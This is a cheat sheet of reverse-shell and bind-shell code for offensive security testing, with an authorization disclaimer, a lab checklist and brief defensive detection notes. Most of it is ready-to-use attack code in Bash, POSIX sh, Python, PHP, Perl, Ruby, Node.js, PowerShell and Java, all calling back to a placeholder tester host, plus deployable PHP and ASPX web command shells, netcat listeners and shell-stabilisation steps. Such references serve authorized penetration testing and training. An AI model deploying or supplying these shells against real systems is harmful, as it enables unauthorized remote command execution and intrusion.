# Reverse and Bind Shell Cheat Sheet

> Use these examples only in systems you own or are explicitly authorized to test. They create interactive command channels and should be limited to isolated labs. Do not use them for persistence, evasion, credential access, or access beyond the approved test scope.

This reference organizes common reverse-shell and bind-shell patterns by interpreter or file type. Replace the placeholders before using an example:

- `LHOST`: the authorized testing machine's reachable IP address
- `LPORT`: an approved listening port
- `RPORT`: an approved port opened on the lab target
- `10.10.10.10`: documentation-only example address; replace it with `LHOST`

## Quick Python File Server

From the directory containing the files you want to share, start a temporary HTTP server:

```bash
python3 -m http.server 8000
```

Download or open a file from another authorized lab machine:

```bash
curl -O http://SERVER_IP:8000/FILE_NAME
wget http://SERVER_IP:8000/FILE_NAME
```

To make the server accessible only from the same machine:

```bash
python3 -m http.server 8000 --bind 127.0.0.1
```

Stop the server with `Ctrl+C` when the transfer is complete.

> This works for transferring any file type, but it serves files as static content. It does not execute PHP, ASP.NET, Python, or other server-side scripts. Use it only for temporary file sharing in an authorized lab, and avoid serving a directory containing credentials or sensitive files.

## Shell Types

| Type | Connection direction | Typical setup | Important exposure |
|---|---|---|---|
| Reverse shell | Target connects to tester | Listener runs on the tester | Usually works through outbound-permitting firewalls |
| Bind shell | Tester connects to target | Listener runs on the target | Opens a network service on the target; use only in isolated labs |

## Listener and Connection Commands

On the testing machine, receive a reverse shell:

```bash
rlwrap nc -lvnp LPORT
```

If `rlwrap` is unavailable:

```bash
nc -lvnp LPORT
```

Connect to a bind shell running on an authorized lab target:

```bash
nc TARGET_IP RPORT
```

Netcat flags vary by implementation. Check `nc -h` if `-p` or `-e` is rejected.

## Bash (`.sh`)

Reverse shell:

```bash
#!/usr/bin/env bash
bash -i >& /dev/tcp/10.10.10.10/LPORT 0>&1
```

Alternative using a named file descriptor:

```bash
#!/usr/bin/env bash
exec 5<>/dev/tcp/10.10.10.10/LPORT
cat <&5 | while read -r line; do "$line" 2>&5 >&5; done
```

Bind shell with traditional Netcat (only where `-e` is supported):

```bash
nc -lvnp RPORT -e /bin/bash
```

## POSIX Shell (`.sh`)

Reverse shell using a FIFO and Netcat:

```sh
#!/bin/sh
rm -f /tmp/lab-shell-pipe
mkfifo /tmp/lab-shell-pipe
cat /tmp/lab-shell-pipe | /bin/sh -i 2>&1 | nc 10.10.10.10 LPORT > /tmp/lab-shell-pipe
```

Bind shell using a FIFO:

```sh
#!/bin/sh
rm -f /tmp/lab-bind-pipe
mkfifo /tmp/lab-bind-pipe
cat /tmp/lab-bind-pipe | /bin/sh -i 2>&1 | nc -l RPORT > /tmp/lab-bind-pipe
```

Delete the FIFO after the lab exercise:

```bash
rm -f /tmp/lab-shell-pipe /tmp/lab-bind-pipe
```

## Python (`.py`)

Reverse shell:

```python
#!/usr/bin/env python3
import os
import pty
import socket

s = socket.socket()
s.connect(("10.10.10.10", LPORT))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
```

Bind shell:

```python
#!/usr/bin/env python3
import os
import pty
import socket

s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", RPORT))
s.listen(1)
client, _ = s.accept()
for fd in (0, 1, 2):
    os.dup2(client.fileno(), fd)
pty.spawn("/bin/sh")
```

## PHP (`.php`)

Reverse shell:

```php
<?php
$socket = fsockopen("10.10.10.10", LPORT);
$process = proc_open("/bin/sh -i", [0 => $socket, 1 => $socket, 2 => $socket], $pipes);
?>
```

Bind shell using PHP's built-in development server and a lab-only command endpoint:

```php
<?php
if (PHP_SAPI !== "cli-server") {
    http_response_code(403);
    exit;
}
$command = $_POST["cmd"] ?? "id";
header("Content-Type: text/plain");
system($command);
?>
```

Run it only on a lab interface, then send commands from the testing machine:

```bash
php -S 0.0.0.0:RPORT shell.php
curl -X POST --data-urlencode 'cmd=id' http://TARGET_IP:RPORT/shell.php
```

This PHP bind example is request/response command execution rather than a fully interactive TTY. Stop the PHP server immediately after testing.

## Perl (`.pl`)

Reverse shell:

```perl
#!/usr/bin/env perl
use strict;
use warnings;
use Socket;

socket(my $socket, PF_INET, SOCK_STREAM, getprotobyname("tcp"));
connect($socket, sockaddr_in(LPORT, inet_aton("10.10.10.10")));
open(STDIN,  ">&", $socket);
open(STDOUT, ">&", $socket);
open(STDERR, ">&", $socket);
exec("/bin/sh", "-i");
```

## Ruby (`.rb`)

Reverse shell:

```ruby
#!/usr/bin/env ruby
require "socket"

socket = TCPSocket.new("10.10.10.10", LPORT)
[STDIN, STDOUT, STDERR].each { |stream| stream.reopen(socket) }
exec("/bin/sh", "-i")
```

## Node.js (`.js`)

Reverse shell:

```javascript
const net = require("net");
const { spawn } = require("child_process");

const socket = net.connect(LPORT, "10.10.10.10", () => {
  const shell = spawn("/bin/sh", ["-i"]);
  socket.pipe(shell.stdin);
  shell.stdout.pipe(socket);
  shell.stderr.pipe(socket);
});
```

Bind shell:

```javascript
const net = require("net");
const { spawn } = require("child_process");

net.createServer((socket) => {
  const shell = spawn("/bin/sh", ["-i"]);
  socket.pipe(shell.stdin);
  shell.stdout.pipe(socket);
  shell.stderr.pipe(socket);
}).listen(RPORT, "0.0.0.0");
```

## PowerShell (`.ps1`)

Reverse shell:

```powershell
$client = [System.Net.Sockets.TcpClient]::new("10.10.10.10", LPORT)
$stream = $client.GetStream()
$reader = [System.IO.StreamReader]::new($stream)
$writer = [System.IO.StreamWriter]::new($stream)
$writer.AutoFlush = $true
$writer.WriteLine("Authorized lab shell connected")

while (($command = $reader.ReadLine()) -ne $null) {
    try {
        $output = (Invoke-Expression $command 2>&1 | Out-String)
    } catch {
        $output = $_ | Out-String
    }
    $writer.WriteLine($output)
}

$client.Close()
```

Bind shell:

```powershell
$listener = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Any, RPORT)
$listener.Start()
$client = $listener.AcceptTcpClient()
$stream = $client.GetStream()
$reader = [System.IO.StreamReader]::new($stream)
$writer = [System.IO.StreamWriter]::new($stream)
$writer.AutoFlush = $true

while (($command = $reader.ReadLine()) -ne $null) {
    try {
        $output = (Invoke-Expression $command 2>&1 | Out-String)
    } catch {
        $output = $_ | Out-String
    }
    $writer.WriteLine($output)
}

$client.Close()
$listener.Stop()
```

## Java (`.java`)

Reverse shell:

```java
import java.io.InputStream;
import java.io.OutputStream;
import java.net.Socket;

public class LabReverseShell {
    public static void main(String[] args) throws Exception {
        Process process = new ProcessBuilder("/bin/sh", "-i").redirectErrorStream(true).start();
        try (Socket socket = new Socket("10.10.10.10", LPORT)) {
            pipe(process.getInputStream(), socket.getOutputStream());
            pipe(socket.getInputStream(), process.getOutputStream());
            process.waitFor();
        }
    }

    private static void pipe(InputStream in, OutputStream out) {
        new Thread(() -> {
            try {
                in.transferTo(out);
                out.flush();
            } catch (Exception ignored) {
                // The other side closing the lab connection ends this pump.
            }
        }).start();
    }
}
```

Replace `LPORT`, then compile and run in the authorized lab:

```bash
javac LabReverseShell.java
java LabReverseShell
```

## ASP.NET (`.aspx`)

Minimal lab-only command page:

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Text" %>
<script runat="server">
protected void RunCommand(object sender, EventArgs e)
{
    var start = new ProcessStartInfo("cmd.exe", "/c " + Command.Text) {
        UseShellExecute = false,
        RedirectStandardOutput = true,
        RedirectStandardError = true,
        CreateNoWindow = true
    };
    using (var process = Process.Start(start)) {
        Output.Text = Server.HtmlEncode(process.StandardOutput.ReadToEnd() + process.StandardError.ReadToEnd());
    }
}
</script>
<form runat="server">
    <asp:TextBox ID="Command" runat="server" />
    <asp:Button runat="server" Text="Run lab command" OnClick="RunCommand" />
    <pre><asp:Literal ID="Output" runat="server" /></pre>
</form>
```

This is a web command shell, not an interactive socket shell. Deploy it only to a disposable, explicitly authorized lab application and remove it immediately afterward.

## Stabilizing a Unix Shell

If Python is installed on the lab target:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Then press `Ctrl-Z` on the testing machine and run:

```bash
stty raw -echo; fg
```

Press Enter, then configure the terminal:

```bash
export TERM=xterm-256color
stty rows 40 columns 120
```

If the terminal display becomes corrupted after disconnecting:

```bash
reset
```

## Lab Checklist

Before testing:

- Confirm the exact host is in scope and interactive shells are permitted.
- Use a disposable VM, container, or course lab and a non-privileged test account.
- Choose an approved port and confirm firewall rules with the lab owner.
- Start packet capture or terminal logging only if the engagement permits it.
- Never insert secrets, customer data, or real credentials into commands or evidence.

After testing:

- Exit the shell and stop every listener or development server.
- Remove uploaded scripts, compiled classes, FIFOs, and other test artifacts.
- Revert temporary firewall rules and terminate leftover processes.
- Record only the minimum evidence needed to demonstrate the authorized finding.
- Rotate any lab-only token accidentally exposed in terminal output.

## Troubleshooting

| Symptom | Check |
|---|---|
| No connection | Confirm `LHOST`, port, routing, listener, and permitted egress |
| Connection closes immediately | Verify the interpreter and shell paths exist |
| Netcat rejects `-e` | Use a FIFO or interpreter-based example |
| Commands run but no prompt appears | Send a command anyway or stabilize the TTY |
| Windows listener fails | Check the local firewall and PowerShell execution policy |
| Bind shell is unreachable | Confirm the target listener and approved inbound firewall rule |

## Defensive Detection Notes

Defenders can look for unusual child processes spawned by web servers, office applications, or scripting engines; outbound connections from server processes; unexpected listening ports; named pipes in temporary directories; and command interpreters with redirected standard input and output. Restrict egress, apply application allowlisting, use least privilege, and alert on suspicious process trees.
